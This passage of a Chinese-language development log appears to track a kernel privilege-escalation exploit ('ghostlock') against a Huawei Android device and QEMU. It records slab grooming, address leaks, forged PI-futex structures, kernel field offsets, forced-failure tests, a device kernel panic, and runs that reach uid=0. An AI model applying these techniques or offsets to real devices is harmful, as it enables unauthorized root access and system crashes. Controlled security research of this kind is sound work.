  释放 shm/payload/sockets），不进 release/walk。
- 新构建 sha256：dev `dca02a6e593083002c86cb47764ef7cf2b349569643598e587848305fcc3588c`、
  scap-null `081f44d3efb324a32519df12eb7265af8c0a503c58fbb0a61fee757c5a4f9a76`、
  d200 `234e6259ad54eb411d0fdd776ede58ce6ca2ce9186724bd768d9ba5799cf2daf`；编译矩阵
  `ghostlock` `dfcae2ab…`、`ghostlock-memfd` `5b6a1449…`；verify-offsets 110/110；
  `build/initramfs-v12.cpio.gz` / `-d200.cpio.gz` 内嵌 sha 核对 MATCH。
- QEMU v12 回归（`work/tmp/run-v12-qemu.sh`，日志 `scap-null-v12-*.log`、统计
  `work/logs/v12-qemu-stats.txt`）：
  * `r1`：**SUCCESS**（87s；align OK dummies=96 slabs=25 o3=25 o0=0 validation d_o3=+1；
    burst slabs 25→27 d_o3=+2 d_o0=+0 OK；spray armed=1；tight spray af_unix=4096；
    fixed window released=70 drain pushes=16；guard 75→74 ok=1；HKIP-PASS；
    write2/3 rc=0/0；B_PROOF_MARKER stage=1 uid=0 euid=0；CLEANUP；无 panic）。
  * `d200`：**SUCCESS**（375s；align OK dummies=128 slabs=25；burst +2 order-3 OK；
    af_unix=4096；guard 75→74 ok=1；HKIP-PASS；write2/3 rc=0/0；
    B_PROOF_MARKER stage=1 uid=0 euid=0；CLEANUP；无 panic）。
- 下一步：按 `handoff/RUNBOOK-R5.md` 跑真机 r5（push dev `dca02a6e…`）。

### 10. R4 设备阈值修订（r5 前，2026-12-17）

- 长 uptime 设备预检：MemFree 57-82MB、MemAvailable 2.34GB（页缓存为主），原 Stage-2
  threshold（shape 要求 MemFree≥2*mb=256MB；dummy 要求 MemFree>100MB）会在 align 前假失败。
- 两审查员 ACCEPT 的设备-only 修订（`#ifdef GL_DEVICE_BUILD`）：
  `order3_shape_mem()` 允许条件改为 `mb 1..256 && MemFree>=16MB && MemAvailable>=2*mb`，
  munmap 后打印 `MemFree before -> after`；`align_mem_can_fork()` 改为
  `MemAvailable>512MB && MemFree>32MB`，`room=min((MemFree-32MB),(MemAvailable-512MB))/256kB`；
  budget abort 行打印 MemFree/MemAvailable。
- 新构建 sha：dev `0b8cd289620b5b8f3fd33185c3c6aa15ab3b65bbf51fcf954514754a0e703743`；
  scap-null `85ddb3b2…`、d200 `d44aa859…`（与 v12 QEMU 回归二进制 `.text/.rodata`
  逐字节相同，`cmp` 验证；QEMU 回归证据继续有效）；ghostlock `7461f06c…`、memfd `c596a3d5…`；
  verify-offsets 110/110。

### 11. 真机 r5（R4 Stage-2 二进制 0b8cd289…）→ guard ok=1，PI walk 触发 kernel panic（2026-12-17 21:16-21:24）

- 预检：boot_id `e00cbb0a…` 未变（r4 同 boot），无 marker/proof/gl；`/data/local/tmp/gl` 旧
  `998226ff…`；MemFree ~57-82MB、MemAvailable 2.34GB（页缓存为主），mm_struct 33 slabs
  (680/740)。push 新设备二进制 `0b8cd289620b5b8f3fd33185c3c6aa15ab3b65bbf51fcf954514754a0e703743`
  （核对一致）；建 0 字节 `gl-full-r5.log`；capture 启动，READY_OK；21:17:10 `setsid ./gl`
  启动（运行期未发设备命令）。
- r5 主机日志（`work/logs/dev-v8-full-r5.log`/`.raw`，raw 8634B；`skill`）：
  * `[groom] shape 128MB: MemFree 41620 -> 163108 kB`（低 MemFree 下 touch+munmap 生效）；
  * `align: dummies=32 slabs 49->49`，`64: 49->50 (d_o3=+1)`，`96: 50->51 (d_o3=+1)`，
    `align: OK dummies=128 slabs=52 (o3=38 o0=14) validation d_o3=+1`；
  * `[gl] live child: start rc=0 pid=8659 (burst, gated)`；
  * `burst: slabs 52 -> 54 (d_o3=+2 d_o0=+0) OK`（pre35+A+post36+B 全为新鲜 order-3）；
  * A ksnitch：`full match at base 0xffffffef40000000 after 190/252`，`best=17/17
    mm=0xfffffff0799b9500`（slot 6/36，order-3 网格）；`target child pid=8619 pre=35`；
    hold 20s + leaker early pin (1025/1025 -> cpu2)；
  * B ksnitch：`full match at base 0xffffffef00000000 after 189/252`，`best=21/21
    mm=0xfffffff05a0fbf00`（网格检查通过）；`live child mm=… pid=8659`；`post=36`；
  * `before free: total_objects=3216 slabs=268`（67 order-3 + 201 order-0）；ballast=1152；
    seeds=16x36；`spray armed=1`；prefill 13/13；`A memfd=2500 open`；
  * release（Fix D）：`tight spray: af_unix=4096`；`fixed window: released=70 ... drain
    pushes=16`；
  * **Fix C guard：`mm slabs 266 -> 265 ok=1`，`total_objects 3144 -> 3108`（-36），
    `objects 2925 -> 2924`（-1）→ 目标 slab 确被 discard（且 total 降幅 36）**；
  * blanket release 后 `after spray: total_objects=2640 slabs=252`；
  * carrier 路径：`W LOCK_PI(inner)=0`、`O LOCK_PI(target)=0`、`CMP_REQUEUE_PI=-1 errno=35`、
    `W WAIT_REQUEUE_PI=-1 e=110`、`[gl] carrier landed on tid 18422; triggering walk`
    （GL_PREWALK_DELAY_MS=200 之后）→ **无 `sched_setattr` 返回/goal 行，主机 capture EOF**
    （+371.957s，21:22:52）。
- 设备侧：21:22:52 ADB 消失；21:23:38 重新枚举；新 boot_id
  `16e7715d-089e-4423-9667-8ef41a2264fc`；`sys.boot.reason=kernel_panic,fatal_exception`；
  `sys.resettype=abnormal:AP_S_PANIC`；`persist.sys.boot.reason.history` 首项
  `kernel_panic,fatal_exception,1797513788`；无 `.gl-boot-once`/proof、无 gl 残余；
  `/data/local/tmp/gl` sha 仍 `0b8cd289…`；`gl-full-r5.log` 设备侧 5171B（f2fs 最后
  checkpoint，为 host raw 前 5171 字节前缀，不含 panic）；已 pull 到
  `work/tmp/devpull/full-v8-r5.devicefile`。r2/r3/r4 日志保留。
- 判读：
  1. R4 align/burst/guard 全部按设计生效：目标 slab 为新鲜 order-3、且确实被 discard
     （guard ok=1，-36 objects）；tight spray 4096 在 close 后立即执行。
  2. panic 发生在首次 PI walk（probe write 的 sched_setattr 内）——即 r1 的疑似同一点，
     但这次 reclaim/guard 已确认成立 ⇒ 需要区分：
     (a) 页归属 miss：discard 的 order-3 块被 tight spray 之外的分配抢走（或 4096 datagram
         的一半分配未覆盖到 S）；(b) 设备内核 walk 路径/结构与 QEMU 不同（Huawei 配置/字段），
         fake lock/waiter/task 在设备上不满足 walk 的读取（几何/结构差异）；(c) 其它
         device-specific（HKIP/HHEE 等）。
  3. 按纪律：panic 后停止、不自动重试；先分析再改代码。

### 12. R6 实现与 QEMU v14（进行中，2026-12-18）

- R6 rev5.4 方案（commit `280ddf6`）经两名独立审查员 ACCEPT；实施 checkpoint
  commit `e96a6dd`（后续测试 hook/审计修正另 commit）。
- 设备 `Image-hma`（只读静态反汇编，CFI thunk `.cfi` 实体）复核 compact fake-page
  字段：
  * `rt_mutex_adjust_prio_chain` @`0xffffff8008243e68`：`add x21,x19,#0x87c`
    (`pi_lock`)、`add x1,x19,#0x888` (`pi_waiters` rb_root)、`[x19,#2184]`/`#2192`
    (`pi_waiters.rb_root` / `rb_leftmost`=`0x890`)、`[x19,#2208]` (`pi_blocked_on`
    =`0x8a0`)、`[x19,#0x28]` (`usage`)。
  * `rt_mutex_setprio.cfi` @`0xffffff80081e12e0`：`[x19,#108]`=`vip_prio` 0x6c、
    `[x19,#284]`=`cpu` 0x11c、`[x19,#316]`=`on_rq` 0x13c、`[x19,#320]`=`prio` 0x140、
    `[x19,#328]`=`normal_prio` 0x148、`[x19,#336]`=`sched_class` 0x150、
    `[x19,#2192]`=`pi_waiters.rb_leftmost` 0x890、`[x19,#2200]`=`pi_top_task` 0x898。
  * `__put_task_struct.cfi` @`0xffffff800817af70`：`[x19,#40]`=`usage` 0x28；
    `try_to_wake_up` @`0xffffff80081d5f38`：`[x0,#0x87c]` `pi_lock`、
    `[x2,#0x8a0]` `pi_blocked_on`；`__schedule` @`0xffffff800a32d170`：task state
    0x18 路径；`mm_update_next_owner.cfi`：`[x0,#808]`=`mm->owner` 0x328。
  * `state/usage/vip_prio/cpu/on_rq/prio/normal_prio/sched_class` 及
    `pi_lock/pi_waiters/leftmost/pi_top_task/pi_blocked_on/switched_from(0x90)` 与
    rev4 复核一致；`scripts/verify-offsets.py` 增补 compact 字段后 **121/121** 通过
    （QEMU rebuilt-kernel 布局）。
- 设备预检（前轮已记录，小测试二进制均已从 `/data/local/tmp` 删除）：netlink
  `NETLINK_USERSOCK` socket 被 SELinux EACCES 拒绝（改用 AF_UNIX stream）；AF_UNIX
  stream `send(36544)` + `recv(MSG_PEEK)` 回读 36544 字节 OK（SO_SNDBUF 8MiB →
  getsockopt 16MiB）；`open("/proc/self/mem", O_PATH)` OK；`/proc/sys/vm/*` 读取
  EACCES；`/proc/slabinfo`、`/proc/zoneinfo` 可读。
- 实施中发现并修正：
  1. `gl_build_page_compact` 模板只复制到 payload offset 0 与 `3776+i*4096`
     （不得按通用 4096 倍数复制，否则会落在 S+320 破坏 page0 模板）。
  2. `r6_zone_read` protection 元组解析在行尾 `)` 后越界读到下一行导致 QEMU
     `reserve` 被误读为 264192（A_FLOOR 误报 276769）；修正循环在 `)`/NUL 停止。
  3. R6 编译门控排除旧 `gl_build_page`/`capture_unix_drain`/`buddy_order3` 调用
     与旧 spray_sockets 初始化；device build 不含 QEMU 测试 hooks。
- QEMU v14 harness（`scripts/qemu-init.c` + `scripts/run-v14-qemu.sh`）：
  `glmatch=1` 写 wmem/rmem_max=8388608、min_free_kbytes=9078、
  extra_free_kbytes=27852，迭代 watermark_scale_factor 使 low≈10668±128；
  `glshape=1` fork OOM-1000 helper 消耗匿名页至 free_p≈117k 后 pause，parent
  ready 握手并监控 helper 存活（死亡则 abort run）。
  首轮 r1（修复前）实测：managed=357781，min=2269，extra=6963，scale=54 →
  low=10637/high=12569，glshape free=117052；因 protection 越界 bug 在 early
  precheck 安全 abort（exit5），未 fork/未泄漏/未 walk。
- QEMU v14 中间调试记录：
  * `v14-r1-d200`：protection 解析越界 bug 在 `r6-early` 安全 abort（exit5，未 fork）。
  * `v14-r2-d200`：runner 脚本在后台运行时被宿主编辑导致 bash 读脚本中途语法错误，
    QEMU 被杀，无有效结果（教训：后台脚本运行期间不得编辑该脚本）。
  * `v14-r3-d200`：修复 protection 后流程走到 `r6-guards: A memfd=649 pathfd=84
    refs=70 ballast=16`（说明 O_PATH/fstat 非 self、A memfd、70+16 memfd、kill 86、
    occ stop、step3b reset 均通过），在 step4a 因 QEMU 无 cgroup 挂载时
    `/proc/self/cgroup` 为空被 `r6_memcg_root` 误判 rc=-1 安全 abort（exit5，
    未 prewarm、未 walk）。修复：cgroup 文件可读但 0 字节按“QEMU 无 memory 行”返回 1；
    非 root memory 路径仍 abort。
- **QEMU v14 `v14-r4-d200` 基本回归：SUCCESS（130s）**
  （`work/logs/v14-r4-d200.log`，binary `scap-null-d200` sha `7f1ce7d8…`，initrd
  `ad9dffa4…`；`scripts/check-v14-log.py` PASS）：
  * glmatch：scale=54 low=10637 high=12569 managed=357781；glshape free=117052。
  * `r6-early`: hh0=0 free=116953 A=116953 floor=14625 batch=31 high=186。
  * `r6-guards`: A memfd=649 pathfd=84 refs=70 ballast=16（O_PATH/fstat 非 self 通过）。
  * `reset_kills=13 reset_drop=28`（step3b 在 13 次 kill 观测到 active 下降 28 并停止）。
  * `r6-prep`: free=64395 A=64395 max_hh_eff=5120 A_FLOOR=14625 C_des=18721 scratch=37442
    A0=64395 A0_req=60259（margin 4136）。
  * `r6-prewarm`: target=41455 N=51474 keep=6435 freed=45039 skbuff_free=45010
    （≥target）；`r6-params`: F_init=74949 F_after=64395 A_post=45583 pad=256 dummy=376
    seed=8 D=16 per_sock_cap=3268 maxmsgs=31049 drain_msgs=26306 seed_dma_free=6
    seed_f4k=10。
  * `r6-drain` Phase1: sent=26304 A=19266 F4k=8 skbuff_free=18747；
    Phase2a: confirmed_empty=1 fallback_slabs=9 conf_pages=1 A_conf0=19348 A_min=19348；
    final: confirmed_empty=1 fallback_slabs=10 conf_pages=1 A_conf0=19348 A_min=19348
    seeded=8。
  * `r6-post`: mm=76/2736/2514->75/2700/2513（精确 -1 slab/-36 objs/active-1），
    skbuff_delta=(0,0)，dma4k_delta=(0,0)，pcp0=179->pcp1=180，hh 0->0，
    free 19348->19348，guard=ok；pcp0=179 ≤ pageset_high-2=184。
  * probe write rc=0；`r6 stream: len=36544 peek=36544 valid=1 slide=0xf3e800000
    2MB_aligned=1`；`HKIP-PID0-VERIFY ... PASS`；`write2/3 rc=0/0`；
    `B_PROOF_MARKER stage=1 uid=0 euid=0`；CLEANUP(bootid-restore) rc=0；无 panic；
    日志无旧 tight spray/order3 spray/second burst。
- 设备只读预检（2026-12-18 03:56，boot_id `16e7715d-089e-4423-9667-8ef41a2264fc`，
  uptime 23596s，**非 fresh-boot**）：`scripts/r6-device-precheck.py` RESULT=PASS
  （记录 `work/tmp/r6-precheck-test.out`）：wmem/rmem_max=8388608 可读；cgroup
  `5:memory:/` root；RLIMIT_NOFILE=32768、RLIMIT_MEMLOCK=67108864；dma-kmalloc-4k
  active/num=82/112 ns=14 F4k=0；skbuff_head_cache 4092/4225 ns169；mm_struct 432/432
  ns12（36 objs/slab）；zone DMA free=99695 min2269 low10668 high12104 managed1436852
  hh=11264 cma=312 reserve=0；CPU2 pageset count161 high378 batch63；A=88119,
  A_FLOOR=14160, C_des=29832, scratch=59664, A0_req=82016（A0≥A0_req 仅差6103 页）。
  注意：设备当前非 fresh-boot 且 free_p 低于计划 §7 的 ~117k 页量级；真机 run 前须按
  RUNBOOK-R6 §0 做 fresh-boot 空闲预检，并对 setup+prewarm 消耗留出余量（不足则
  fail-closed 不启动/等待空闲，不硬跑）。
- 设备小测试（2026-12-18 04:0x，boot_id `16e7715d…`，二进制仅写 `/data/local/tmp` 后即删）：
  * `work/tmp/opathtest`：`child=10210 mem_fd=3 path_fd=4 fstat=0/0 dev=5/5 ino=417936/417936
    same=1 uid=2000`（O_PATH 非 self 硬门 PASS，与 memfd 同 st_dev/st_ino）。
  * `work/tmp/streamtest`：`sndbuf=16777216 send=36544 errno=0 nr_skb 1652->1652`，
    `peek=36544 errno=0 match=1`，`opath mem fd=5 errno=0`（SO_SNDBUF≥16MiB 与
    AF_UNIX stream 36544 send/MSG_PEEK 回读 PASS）。
  * 两临时文件已从 `/data/local/tmp` 删除（`ls` 报 No such file）。
- **QEMU v14 `v14-r1-scap-null` 基本回归：SUCCESS（260s）**
  （`work/logs/v14-r1-scap-null.log`，binary `scap-null` sha `26c0afce…`，initrd
  `3a11c44a…`；`check-v14-log.py` PASS）：
  * glmatch/glshape 同前（free=117052）；`r6-early`: hh0=0 free=116931 A=116931
    floor=14625 batch=31 high=186。
  * `r6-prep`: free=64428 A=64428 max_hh_eff=5120 A0=64428 A0_req=60259；
    `r6-prewarm`: target=41428 N=51443 keep=6431 freed=45012 skbuff_free=44704。
  * `r6-drain` Phase1: sent=26368 A=19189 F4k=24 skbuff_free=18659；
    Phase2a: confirmed_empty=1 fallback_slabs=25 conf_pages=1 A_conf0=19312 A_min=19312；
    final: confirmed_empty=1 fallback_slabs=26 conf_pages=1 A_conf0=19312 A_min=19312
    seeded=8。
  * `r6-post`: mm=74/2664/2442->73/2628/2441，skbuff_delta=(0,0)，dma4k_delta=(0,0)，
    pcp0=177->pcp1=178，hh=0->0，free=19312->19312，guard=ok；probe write rc=0；
    `r6 stream: len=36544 peek=36544 valid=1 slide=0x11a800000 2MB_aligned=1`；
    `HKIP-PID0-VERIFY ... PASS`；`write2/3 rc=0/0`；
    `B_PROOF_MARKER stage=1 uid=0 euid=0`；CLEANUP rc=0；无 panic。
- 设备 fresh-boot 预检（2026-12-18 04:00 重启，boot_id `fd170350-3380-47eb-8486-1919bf8da357`）：
  * 重启后 uptime 48s free_p=60472、uptime 139s free_p=21882（开机后台服务占用；
    `/proc/self/cgroup` `5:memory:/` root；wmem/rmem_max=8388608 可读；限制32768/
    64MB 均 PASS；dma4k 64/64 F4k=0；cma=0/hh=0）。
  * 在 uptime 186s 执行 `adb shell am kill-all`（rc=0，清理后台进程，符合用户
    “重启/清后台腾空间”授权方向；不写系统分区），free_p 立即升至 139773 页、MemFree
    559MB；随后 fresh 预检（`work/tmp/r6-precheck-fresh-killall.out`）RESULT=PASS：
    uptime~? free=148145, min=2382, low=10781, high=12217, managed=1436851, hh=0,
    cma=2900, reserve=0, CPU2 pcp count280 high378 batch63；A=145245, A_FLOOR=14273,
    C_des=21269, scratch=42538, A0_req=65003（A0 余量 ~80k 页，覆盖 setup/prewarm）。
  * 真机 r6 前预检需 free_p 足够（本次实测清后台后 148k 页）；若不足则先 `am kill-all`
    或重启等待空闲，并重跑 `scripts/r6-device-precheck.py`，不硬跑。
- **QEMU v14 强制测试 `v14-forced-H`（H=HIGHATOMIC pageblock）**：按预期 fail-closed
  （405s，`work/logs/v14-forced-H.log`/`.gdb`；0 panic，未进入 probe/walk）：
  * GDB 在 preclose pause 前/后读取：`S=0xffffffe2db468000 pfn=0x5b468 pbf=0xffffffe31ffffec0
    wordidx=6 wbit=52 oldmt=0 -> newmt=4`（HIGHATOMIC，不改 hh）；
    `zone=... highatomic=0`；`fa[3..10]` 的 `U/M/R/H/C/I` 全部 `empty=1`、`nr_free=0`
    （G1 空 order≥3 证据；drain confirmation 后）。
  * 后续：`r6-post`: mm 76/2736/2514->75/2700/2513（guard ok），skbuff/dma4k Δ=(0,0)，
    pcp0=159->pcp1=152（want+1，Δ=-7=8×order-0 fallback 路径），hh 0->0，
    free 19308->19340，guard=fail；
    `ABORT-CAPTURE-VERIFY: mm_guard=1 skbuff_delta=(0,0) dma4k_delta=(0,0)
    pcp=159->152 want=160 hh=0/0/0 f4k_post=18` exit6；无 probe write/无 panic。
  * 说明：S 进 HIGHATOMIC 链表后 frag order-3 分配失败回退 8×order-0，被 PCP Δ 检查
    walk 前拦截。
- 设备 fresh-boot 清后台后的长期观测（2026-12-18 04:0x，boot_id `fd170350…`）：
  uptime~316s free_p=502266、cma=22888；uptime~352s free=501729、cma=21341；
  uptime~381s free=356203、cma=47；uptime~448-480s free=357450-358852、cma=47、
  hh=0。说明系统异步重启服务后 free_p 稳定在 ~356k 页（MemFree~1.43GB），cma 回落
  到 47（≤8192）。该 free_p 高于 R6 prewarm 配额上限估算（约 205k 页），直接跑会在
  step4b 安全 abort；拟用独立只读审查中的 `memhold` 增补把 free_p 整理到 160k 页附近
  （`work/diag/DEVICE-FIX-PLAN-R6-ADDENDUM-MEMHOLD.md`，待两名审查员 ACCEPT）。
- 设备 memhold 增补相关只读观测（2026-12-18，boot_id `fd170350…`）：
  * adb shell 的 `/proc/self/oom_score_adj = -1000`（oom_score 0）；`setsid` 启动的
    memhold 将继承该值（预检脚本硬门要求 `/proc/<pid>/oom_score_adj == -1000`）。
  * `/proc/swaps` 读取 Permission denied；`/proc/meminfo`: SwapTotal=2867196 kB、
    SwapFree=2039036 kB（zram swap 存在，memhold 匿名页理论可被 swap 回收 → 残余）。
  * 稳定 free_p=350739–358852 页、cma=47、hh=0（uptime 782s 仍稳定）。
  * memhold 增补首轮审查：reviewer A ACCEPT（附修正项）；reviewer B REJECT（要求
    数值 slip 修正、预检/RUNBOOK/memhold 加固、quiescence/held/RSS/pid/oom_adj/swap
    硬门、LMK 风险修正）。rev2 已按两方要求实现并送两名审查员复核（待回）。
- **QEMU v14 强制测试 `v14-forced-ISO`（ISOLATE pageblock）**：按预期 fail-closed
  （602s，`work/logs/v14-forced-ISO.log`/`.gdb`；0 panic，未 walk）：
  * GDB：`S=0xfffffffc9bfb0000 memstart=0xffffffc3c0000000 pfn=0x5bfb0 pbf=0xfffffffcdffffec0
    wordidx=6 wbit=60 oldmt=0 -> newmt=5`；`fa[3..10]` U/M/R/H/C/I 全 empty=1、
    nr_free=0（G1 空）；highatomic=0。
  * r6-post：mm 75/2700/2478->74/2664/2477 guard ok、skbuff/dma4k Δ=(0,0)、
    pcp0=168->pcp1=161（want169，Δ=-7 fallback）、hh0、free19320->19321、guard=fail；
    `ABORT-CAPTURE-VERIFY ... pcp=168->161 want=169 ... f4k_post=10` exit6；无 probe。
- **设备 oom/swap 精确输出文件**（2026-12-18，boot_id `fd170350…`，uptime1078s）：
  `work/tmp/r6-device-oom-swap.txt` 内容：`oom_score_adj=-1000`、`oom_score=0`、
  `MemFree 1289228 kB`、`MemAvailable 3646728 kB`、`SwapTotal 2867196 kB`、
  `SwapFree 2050812 kB`、`/proc/swaps: Permission denied`、zone DMA `pages free
  322514`、`nr_free_cma 0`、`nr_highatomic 0`。该文件作为 addendum rev3 的实测证据。
- **设备 r6 启动前预检在真机执行（2026-12-18 04:20，boot_id `fd170350…`，未启动 gl）**：
  * fresh boot 新 boot id；0.1 O_PATH 非 self PASS（child=8220 same=1 uid2000）；
    0.2 streamtest 写 `/data/local/tmp/streamtest-r6.log`：sndbuf=16777216、
    send=36544 errno=0、peek=36544 match=1；两临时二进制已删。
  * `am kill-all` rc=0；等待稳定读数 free_p 339754→338616（10s 差1138≤2000、
    相对<5%）、cma=732、hh=0（在 [320000,390000] quiescence 窗口）。
  * push gl sha `ec2b405c…` 与 memhold sha `e2a28d82…` 核对；memhold 启动
    `MEMHOLD pid=8269 free=159941 target=160000 held=177393 zone=DMA`；
    `ps` 单实例 `shell 8269 ... memhold`。
  * `scripts/r6-device-precheck.py`（rev3 全门）RESULT=PASS（记录
    `work/tmp/r6-precheck-device-now.out`）：memhold pid8269 alive、
    oom_score_adj=-1000、VmRSS=710112 kB≥4*177393-4096=705476 kB；
    swap SwapTotal2867196/SwapFree2085116 kB；slab geometry skbuff 25/2、
    dma512 32/4、dma4k 8/8 ns13 F4k=0、mm 36/8；zone DMA free=158230 min2382
    low10781 high12217 managed1436851 hh=0 cma=0 reserve=0；CPU2 pageset
    count=388 high378 batch63；A=158230 A_FLOOR=14273 C_des=18369 scratch=36738
    A0_req=59203；估算 F_init=116230 target=73751 N=88383 keep=11048 discard=77335
    prewarm_pages=18120 F_after=98110 A0_est=98110 skbuff_need2=71612
    skbuff_est=77005 sndbuf_obs=16777216；PASS。
  * memhold 保持运行（pid8269）；尚未启动 gl（等待 QEMU gate/残余签署）。
- **memhold 增补 rev3 独立审查**：reviewer A ACCEPT（修完非阻塞文档 nits 后）、
  reviewer B ACCEPT（条件：RUNBOOK 前置项须实际完成；scale160000 QEMU 回归作为设备
  前置门）。两名审查员均确认 F0=160k 数值、Phase1 最坏界（maxmsgs 到 A_FLOOR
  fail-closed；可通过最坏 62746/A≈18369）、memhold 加固、precheck/RUNBOOK 硬门与
  LMK/swap 残余记录；增补文件 `work/diag/DEVICE-FIX-PLAN-R6-ADDENDUM-MEMHOLD.md`
  (commit `bd8fecb`)。
- **QEMU v14 强制测试 `v14-forced-PCPHIGH`（CPU2 pageset.count 推到 high-1）**：按预期
  fail-closed（419s，`work/logs/v14-forced-PCPHIGH.log`/`.gdb`；0 panic）：
  * GDB prebaseline pause：`zone=0xffffff9f429c5c80 pageset=0xffffff9f422cba38
    per2=0x4a5dc98000 pcp2=0xffffffe99ff63a38 count=201 high=186 batch=31`；
    log high=186；设置 `count=high-1=185`。
  * exploit 最终 baseline 检查：`ABORT-CAPTURE-PREP: final baseline pcp0=185
    pageset_high=186 batch=31 (want pcp0<=high-2, batch>8)`，exit5，未 close/send/walk。
- **设备二进制重建 .text 一致性**：加入 QEMU-only 测试 hooks 后重建
  `ghostlock-dev-unix-null` 全文件 sha 由 `ec2b405c…` 变为
  `845e173677f648c7439deb245c8eca5a298fd603f8683adea6edcd5118af1d61`
  （仅 DWARF 行号随源码行移位变化）；用 objcopy 提取 .text 比对：
  旧设备 binary（已从 `/data/local/tmp/gl` pull 到 `work/tmp/gl-device-ec2b.bin`）
  与新 binary 的 .text sha 均为 `e38257321c0f1b591e597ec9e887507a984d03f732eb203a0b691b781ec11646`
  `cmp` 一致。真机启动前需 push 新 845e… 并更新 RUNBOOK sha 记录（re-push 后
  重新 precheck）。
- **QEMU v14 强制测试 `v14-forced-FALLBACK`（GDB 强制 alloc_skb_with_frags order-3
  返回 NULL → 8×order-0 回退）**：按预期 fail-closed（152s，0 panic，未 walk）：
  * GDB preclose pause：`hbreak __alloc_pages_nodemask if $w1==3` 命中，
    `[gdb-force] FRAGFALLBACK intercepted order-3 __alloc_pages_nodemask -> forcing NULL`；
  * r6-post：mm 75/2700/2478->74/2664/2477 guard ok、skbuff/dma4k Δ=(0,0)、
    pcp0=168->pcp1=161（want169，Δ=-7）、hh0、free19314->19315、guard=fail；
    `ABORT-CAPTURE-VERIFY ... pcp=168->161 want=169 ... f4k_post=34` exit6；无 probe/panic。
- **QEMU 测试加速（仅 QEMU harness）**：`-seed <n>` 控制 guest RNG/KASLR；搜索到
  `-seed 15` → linear map base `0xffffffc240000000`（index 8/252），KernelSnitch
  候选扫描显著缩短；已确认两次启动 memory base 一致（find-seed 0.37s/次）。后续
  QEMU 测试用 `QEMU_SEED=15`（不改 exploit 代码；device 无关）。注意曾因修改
  `scripts/run-v14-forced.sh` 时漏掉 `-m "$MEM"` 导致4次 128MB 启动失败（非测试
  结果，已修复并重跑；仅记录教训）。
- **QEMU v14 强制测试 `v14-forced-STEAL_DMA`（post-baseline 消耗 dma4k 空闲并强制新 slab）**：
  按预期 fail-closed（91s, QEMU_SEED=15，0 panic，未 walk）：
  * `[r6-test] STEAL_DMA filled new dma4k slab (slabs 3359 -> 3360) after 9 msgs`；
  * r6-post：mm 75/2700/2478->74/2664/2477 guard ok、skbuff_delta=(0,0)、
    dma4k_delta=(9,16)（非0）、pcp0=154->pcp1=139（want155）、hh0、free19333->19333、
    guard=fail；`ABORT-CAPTURE-VERIFY ... dma4k_delta=(9,16) pcp=154->139 ...` exit6；
    无 probe/panic。
- **最终 QEMU 构建（含 ORDER3/AMBIG/STEAL_SKB 修复，device .text 不变）**：
  * dev-unix-null sha `88f8c9ed3cc54511dcf14e6f24d82c7f7aabf67ada2bad267d82a79515b39d8d`
    （.text sha `e3825732…` 与设备已测 ec2b binary/旧 845e 相同）；
  * scap-null `6fa5b166e616fd0919a30a01191a6b5430f7f0a137baba5a2fb371e81079bf92`；
    scap-null-d200 `60f084998731328526665a1aad26463ee70b4747b75777ffce3d93e5fc169052`；
    initramfs-v14-d200 `275c865a55a1653dcaaad0abcc8a980a1129062cade2b3802b9f7d93c11af8b4`；
    initramfs-v14 `0b9d5f7e1d89b1034db0c338e523084807b3cc3319fddcfbf03b501bc66cafb3`；
  * 注：device build 不含 QEMU-only hooks；全文件 sha 变化只来自 DWARF 行号；
    RUNBOOK-R6 已更新期望 gl sha=`88f8c9ed…`，真机启动前将重新 push 并核对。
- **QEMU v14 最终构建强制测试 `v14-forced-STEAL_SKB`（post-baseline 消耗 skbuff 空闲并
  填满新 slab）**：按预期 fail-closed（`work/logs/v14-forced-STEAL_SKB.log`；0 panic）：
  * `[r6-test] STEAL_SKB filled new skbuff slab (slabs 2082 -> 2083) after 18718 msgs`
    （free_vis+hidden 消耗到新 slab 后补24条填满；hook 初版16000上限/slabinfo每msg
    读导致慢/假 abort，已改为 free_vis 批量 + 逐条探测/封顶19000内并重建）；
  * r6-post：mm guard ok、skbuff_delta=(2,50)、dma4k_delta=(0,0)、pcp0=168->pcp1=169
    （+1）、hh0、free19314->19314、guard=fail；`ABORT-CAPTURE-VERIFY ... skbuff_delta=
    (2,50) pcp=168->169 want=169 ...` exit6；无 probe/panic。
- **QEMU v14 强制测试 `v14-forced-ORDER3` 首版失败原因与修正**：
  * 首版 hook 在 confirm 开始才发送 48832B dgram 试图制造 order3 块，但此时 Phase1
    已耗尽 UMR order3，该 send 自身也回退 8×order0，故 conf_pages 仍=1（未触发
    (1,8) 路径）；日志 `v14-forced-ORDER3.log` 仍 SUCCESS 但未验证 (1,8)。
  * 修正：在 step0（seed/prewarm/drain 之前，UMR order3 充足时）创建两对 dgram socket，
    各发送一条 48832B（order3 frag）并保持排队；在 Phase2a 与 final confirmation 开始
    处各 recv 释放一对，把 order3 页释放回 buddy，再执行单条确认（应见 (1,8)）。
- **QEMU v14 强制测试 `v14-forced-AMBIG`**：按预期 fail-closed（95s，seed15，0 panic）：
  `[reclaim] ABORT-DRAIN-AMBIG: confirm delta=(10,10) iter=0`（Phase2a 首条确认后注入
  9 条额外 drain 消息导致 dma4k Δ=(10,10) 非允许值），exit5，未 walk。
- **最终 device/QEMU 构建（ORDER3 修正后，device .text 仍不变）**：
  * ghostlock-dev-unix-null sha `c1809246a2aa1cf1f3632ec1b4025bc5c2ae5c94732f40cbad3abf49669490f1`
    （.text sha `e3825732…` 仍与设备已测 ec2b 逐字节相同）；RUNBOOK-R6 期望 sha 已更新
  * ghostlock-scap-null sha `11f8c2e5c5c152d3510fa9c51edec753355b453f70bd944cfc3693145f2ea7bd`；
    ghostlock-scap-null-d200 sha `384b96463da45107272fd1832b1fe838823378c9dddd35a94d9ef5260e38d1cd`；
    initramfs-v14-d200 sha `018f0fae08cf6602a67a9d35deafa96ddc6bbe8a51ccc434cbd7c097eea24264`；
    initramfs-v14 sha `6ce20749e185f33af522a38eb0fbd2410f403eedaee218ad3a60ad4b06b663c0`。
- **QEMU v14 强制测试 `v14-forced-ORDER3`（修正版，step0 预持两条 order3 frag，在 Phase2a
  与 final confirmation 各释放一条）**：SUCCESS（seed15，0 panic）：
  * `r6-drain` Phase2a: `confirmed_empty=1 fallback_slabs=33 conf_pages=9`
    （=1 final fallback + 8 pages order3 slab；证明 (1,8) Δ 被正确识别并继续排空）；
    final confirmation: `confirmed_empty=1 fallback_slabs=34 conf_pages=9`；
  * r6-post：mm guard ok、skbuff/dma4k Δ0、pcp0=165->pcp1=166、hh0、guard=ok；
    `r6 stream valid=1 slide=0x14a4800000`；HKIP-PID0-VERIFY PASS；
